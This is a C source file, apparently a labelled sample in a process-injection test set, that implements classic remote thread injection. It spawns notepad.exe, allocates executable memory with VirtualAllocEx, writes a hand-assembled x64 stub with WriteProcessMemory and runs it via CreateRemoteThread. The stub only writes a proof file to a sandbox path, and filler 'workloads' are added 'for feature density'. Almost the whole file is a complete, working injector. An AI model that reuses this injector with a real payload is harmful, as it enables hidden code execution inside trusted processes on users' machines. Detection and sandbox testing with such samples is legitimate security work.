// SAMPLE: g1_02 | Classic Remote Thread Injection | Group: Process Injection
//
// Description:
//   Spawns a target process (notepad.exe), allocates memory in the remote process
//   via VirtualAllocEx with PAGE_EXECUTE_READWRITE, writes an x64 machine code payload
//   and parameters via WriteProcessMemory, and executes the payload remotely
//   via CreateRemoteThread.
//
// C1 Verification Rule:
//   Proof file MUST be written by the injected thread executing inside the remote
//   process space (notepad.exe). Injector main process does NOT write the proof.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g1_02_remote_thread.exe g1_02_remote_thread.c

#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>

/* ── Inline C1 proof definitions (no external header dependency) ── */
#ifndef C1_PROOF_PATH
#define C1_PROOF_PATH "C:\\C1_Sandbox\\c1_proof.txt"
#endif

#define SAMPLE_ID      "g1_02_remote_thread"
#define TECHNIQUE_NAME "RemoteThreadInjection"

/* Memory layout offsets inside remote 4KB allocation */
#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

/* ── CRC32 implementation (standard polynomial 0xEDB88320) ── */
static uint32_t g_crc32_table[256];
static int g_crc32_ready = 0;

static void build_crc32_table(void) {
    if (g_crc32_ready) return;
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t crc = i;
        for (int j = 0; j < 8; j++)
            crc = (crc & 1) ? (0xEDB88320u ^ (crc >> 1)) : (crc >> 1);
        g_crc32_table[i] = crc;
    }
    g_crc32_ready = 1;
}

static uint32_t compute_crc32(const char *data, size_t len) {
    build_crc32_table();
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < len; i++)
        crc = g_crc32_table[(crc ^ (unsigned char)data[i]) & 0xFF] ^ (crc >> 8);
    return crc ^ 0xFFFFFFFFu;
}

/* ── Auxiliary workload: bitwise CRC32 (no table, for redundancy) ── */
static uint32_t compute_crc32_bitwise(const unsigned char *data, size_t len) {
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < len; i++) {
        crc ^= data[i];
        for (int bit = 0; bit < 8; bit++) {
            if (crc & 1)
                crc = (crc >> 1) ^ 0xEDB88320u;
            else
                crc >>= 1;
        }
    }
    return crc ^ 0xFFFFFFFFu;
}

/* ── Auxiliary workload: small matrix multiplication ── */
static void matrix_multiply_4x4(const double A[4][4], const double B[4][4], double C[4][4]) {
    for (int i = 0; i < 4; i++) {
        for (int j = 0; j < 4; j++) {
            double sum = 0.0;
            for (int k = 0; k < 4; k++)
                sum += A[i][k] * B[k][j];
            C[i][j] = sum;
        }
    }
}

/* ── Remote parameters structure ── */
typedef struct _REMOTE_PARAMS {
    UINT_PTR pfnCreateFileA;
    UINT_PTR pfnWriteFile;
    UINT_PTR pfnCloseHandle;
    UINT_PTR pfnExitThread;
    UINT_PTR pProofFilePath;
    UINT_PTR pProofString;
    DWORD    dwProofStringLen;
    DWORD    dwBytesWritten;
} REMOTE_PARAMS;

/* ── API resolution container ── */
typedef struct _API_RESOLUTION {
    UINT_PTR CreateFileA;
    UINT_PTR WriteFile;
    UINT_PTR CloseHandle;
    UINT_PTR ExitThread;
} API_RESOLUTION;

/* ── Remote buffer management ── */
typedef struct _REMOTE_BUFFER {
    HANDLE hProcess;
    LPVOID pBase;
    BYTE*  pStub;
    BYTE*  pParams;
    BYTE*  pFilePath;
    BYTE*  pProofStr;
    SIZE_T allocSize;
} REMOTE_BUFFER;

/* ── Injection state machine ── */
typedef enum _INJECT_STATE {
    STATE_INIT = 0,
    STATE_RESOLVED,
    STATE_SPAWNED,
    STATE_ALLOCATED,
    STATE_WRITTEN,
    STATE_EXECUTED,
    STATE_VERIFIED,
    STATE_FAILED
} INJECT_STATE;

static INJECT_STATE advance_state(INJECT_STATE current, int success) {
    switch (current) {
        case STATE_INIT:      return success ? STATE_RESOLVED : STATE_FAILED;
        case STATE_RESOLVED:  return success ? STATE_SPAWNED : STATE_FAILED;
        case STATE_SPAWNED:   return success ? STATE_ALLOCATED : STATE_FAILED;
        case STATE_ALLOCATED: return success ? STATE_WRITTEN : STATE_FAILED;
        case STATE_WRITTEN:   return success ? STATE_EXECUTED : STATE_FAILED;
        case STATE_EXECUTED:  return success ? STATE_VERIFIED : STATE_FAILED;
        default:              return current;
    }
}

/*
 * Pure x64 machine code routine executed inside remote process (notepad.exe).
 * RCX points to REMOTE_PARAMS.
 * Calls CreateFileA, WriteFile, CloseHandle, and ExitThread(0).
 */
static const unsigned char g_RemoteStubX64[] = {
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x20,                         // mov rcx, [rbx + 0x20] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x24,                                     // je to exit (+0x24 bytes)
    0x49, 0x89, 0xC4,                               // mov r12, rax (hFile)
    0x4C, 0x89, 0xE1,                               // mov rcx, r12 (hFile)
    0x48, 0x8B, 0x53, 0x28,                         // mov rdx, [rbx + 0x28] (proofStr)
    0x44, 0x8B, 0x43, 0x30,                         // mov r8d, [rbx + 0x30] (strLen)
    0x4C, 0x8D, 0x4B, 0x34,                         // lea r9, [rbx + 0x34] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x4C, 0x89, 0xE1,                               // mov rcx, r12 (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    // exit:
    0x31, 0xC9,                                     // xor ecx, ecx (exitCode = 0)
    0xFF, 0x53, 0x18,                               // call [rbx + 0x18] (pfnExitThread)
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0xC3                                            // ret
};

/* ── Dynamic API Resolution via LoadLibraryA + GetProcAddress ── */
static int resolve_apis(API_RESOLUTION *apis) {
    HMODULE hKernel32 = LoadLibraryA("kernel32.dll");
    if (!hKernel32) {
        hKernel32 = GetModuleHandleA("kernel32.dll");
        if (!hKernel32) return 0;
    }

    apis->CreateFileA = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    apis->WriteFile   = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    apis->CloseHandle = (UINT_PTR)GetProcAddress(hKernel32, "CloseHandle");
    apis->ExitThread  = (UINT_PTR)GetProcAddress(hKernel32, "ExitThread");

    return (apis->CreateFileA && apis->WriteFile &&
            apis->CloseHandle && apis->ExitThread) ? 1 : 0;
}

/* ── Remote buffer setup/teardown ── */
static int setup_remote_buffer(REMOTE_BUFFER *buf, HANDLE hProcess, SIZE_T size) {
    buf->hProcess = hProcess;
    buf->allocSize = size;
    buf->pBase = VirtualAllocEx(hProcess, NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!buf->pBase) return 0;

    buf->pStub     = (BYTE*)buf->pBase + OFFSET_STUB;
    buf->pParams   = (BYTE*)buf->pBase + OFFSET_PARAMS;
    buf->pFilePath = (BYTE*)buf->pBase + OFFSET_FILEPATH;
    buf->pProofStr = (BYTE*)buf->pBase + OFFSET_PROOFSTR;

    return 1;
}

static void cleanup_remote_buffer(REMOTE_BUFFER *buf) {
    if (buf->pBase) {
        VirtualFreeEx(buf->hProcess, buf->pBase, 0, MEM_RELEASE);
        buf->pBase = NULL;
    }
}

/* ── Invariant computation: validate parameter pointer ordering ── */
static int validate_params_alignment(const REMOTE_PARAMS *params) {
    return (params->pProofFilePath >= params->pProofString) ? 1 : 0;
}

/* ── Format C1 proof string (self-contained, no external header) ── */
static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size) {
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | (uint64_t)ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = compute_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

int main(void) {
    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    /* ── Auxiliary workload: matrix multiplication for feature density ── */
    double matA[4][4] = {{1,2,3,4},{5,6,7,8},{9,10,11,12},{13,14,15,16}};
    double matB[4][4] = {{2,0,0,0},{0,2,0,0},{0,0,2,0},{0,0,0,2}};
    double matC[4][4];
    matrix_multiply_4x4(matA, matB, matC);
    volatile double mat_sink = matC[0][0] + matC[3][3];
    (void)mat_sink;

    /* ── Auxiliary workload: payload checksum (two methods for redundancy) ── */
    uint32_t stub_crc_table = compute_crc32((const char *)g_RemoteStubX64, sizeof(g_RemoteStubX64));
    uint32_t stub_crc_bitwise = compute_crc32_bitwise(g_RemoteStubX64, sizeof(g_RemoteStubX64));
    printf("[+] Payload stub checksum (table): 0x%08x\n", stub_crc_table);
    printf("[+] Payload stub checksum (bitwise): 0x%08x\n", stub_crc_bitwise);

    /* ── State machine initialization ── */
    INJECT_STATE state = STATE_INIT;
    API_RESOLUTION apis;
    memset(&apis, 0, sizeof(apis));

    /* ── Step 1: Resolve kernel32 APIs dynamically ── */
    int resolve_ok = resolve_apis(&apis);
    state = advance_state(state, resolve_ok);

    if (state == STATE_FAILED) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs from kernel32.\n");
        return EXIT_FAILURE;
    }

    /* ── Step 2: Spawn victim process (notepad.exe) ── */
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si);

    char targetCmd[] = "notepad.exe";
    int spawn_ok = CreateProcessA(NULL, targetCmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    state = advance_state(state, spawn_ok);

    if (state == STATE_FAILED) {
        fprintf(stderr, "[-] Failed to spawn target process: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Target process spawned (PID: %lu, handle: %p)\n", pi.dwProcessId, pi.hProcess);

    Sleep(300);

    /* ── Step 3: Allocate remote memory ── */
    REMOTE_BUFFER remoteBuf;
    memset(&remoteBuf, 0, sizeof(remoteBuf));

    int alloc_ok = setup_remote_buffer(&remoteBuf, pi.hProcess, 4096);
    state = advance_state(state, alloc_ok);

    if (state == STATE_FAILED) {
        fprintf(stderr, "[-] VirtualAllocEx failed: %lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }
    printf("[+] Allocated remote memory in PID %lu at: 0x%p\n", pi.dwProcessId, remoteBuf.pBase);

    /* ── Step 4: Construct remote buffer contents ── */
    char proofFilePath[] = C1_PROOF_PATH;
    char proofString[512] = {0};
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));

    REMOTE_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA   = apis.CreateFileA;
    params.pfnWriteFile     = apis.WriteFile;
    params.pfnCloseHandle   = apis.CloseHandle;
    params.pfnExitThread    = apis.ExitThread;
    params.pProofFilePath   = (UINT_PTR)remoteBuf.pFilePath;
    params.pProofString     = (UINT_PTR)remoteBuf.pProofStr;
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;

    /* Invariant check */
    if (!validate_params_alignment(&params)) {
        fprintf(stderr, "[-] Parameter alignment validation failed.\n");
        cleanup_remote_buffer(&remoteBuf);
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }

    /* ── Step 5: Write stub and data to target process ── */
    SIZE_T written = 0;
    WriteProcessMemory(pi.hProcess, remoteBuf.pStub, g_RemoteStubX64, sizeof(g_RemoteStubX64), &written);
    WriteProcessMemory(pi.hProcess, remoteBuf.pParams, &params, sizeof(params), &written);
    WriteProcessMemory(pi.hProcess, remoteBuf.pFilePath, proofFilePath, sizeof(proofFilePath), &written);
    WriteProcessMemory(pi.hProcess, remoteBuf.pProofStr, proofString, (SIZE_T)proofLen, &written);

    state = advance_state(state, 1);
    printf("[+] Injected execution stub and parameters into remote process.\n");

    /* ── Step 6: Execute payload via CreateRemoteThread ── */
    DWORD remoteThreadId = 0;
    HANDLE hRemoteThread = CreateRemoteThread(
        pi.hProcess,
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)remoteBuf.pStub,
        (LPVOID)remoteBuf.pParams,
        0,
        &remoteThreadId
    );

    if (!hRemoteThread) {
        fprintf(stderr, "[-] CreateRemoteThread failed: %lu\n", GetLastError());
        cleanup_remote_buffer(&remoteBuf);
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }

    state = advance_state(state, 1);
    printf("[+] Remote thread created (TID: %lu). Waiting for execution...\n", remoteThreadId);

    /* ── Step 7: Wait for remote thread completion ── */
    WaitForSingleObject(hRemoteThread, 5000);
    CloseHandle(hRemoteThread);

    /* ── Step 8: Verify proof file existence ── */
    DWORD fileAttr = GetFileAttributesA(C1_PROOF_PATH);
    BOOL verified = (fileAttr != INVALID_FILE_ATTRIBUTES);
    state = advance_state(state, verified ? 1 : 0);

    /* ── Step 9: Cleanup ── */
    cleanup_remote_buffer(&remoteBuf);
    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    if (!verified) {
        fprintf(stderr, "[-] Proof file %s not found after remote thread execution!\n", C1_PROOF_PATH);
        return EXIT_FAILURE;
    }

    printf("[+] Remote thread injection executed successfully. Proof verified.\n");
    return EXIT_SUCCESS;
}
